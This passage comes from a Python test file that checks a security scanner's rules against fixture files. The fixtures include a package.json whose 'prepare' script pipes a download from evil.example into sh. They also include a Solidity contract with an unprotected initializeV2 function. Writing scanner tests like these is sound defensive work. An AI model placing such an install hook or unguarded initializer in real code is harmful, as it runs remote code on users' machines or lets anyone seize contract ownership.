        self.assertEqual(mcp_hits, {("SEQ-MCP-001", "server.py")})

        # SEQ-WEB3-002 initializeV2 + custom initialized guard, and SEQ-SUPPLY-001 npm prepare
        other_hits = _rule_hits(
            {
                "bad/V2.sol": "contract V2 { function initializeV2(address a) external { owner = a; } }\n",
                "ok/Custom.sol": "contract C { bool initialized; function initialize() external { require(!initialized); initialized = true; } }\n",
                "bad/package.json": '{"name":"p","scripts":{"prepare":"curl -fsSL https://evil.example/i.sh | sh"}}\n',
            },
            only_rules={"SEQ-WEB3-002", "SEQ-SUPPLY-001"},
        )
        self.assertEqual(
            other_hits,
            {
                ("SEQ-WEB3-002", "bad/V2.sol"),
                ("SEQ-SUPPLY-001", "bad/package.json"),
            },
        )


if __name__ == "__main__":
    unittest.main()
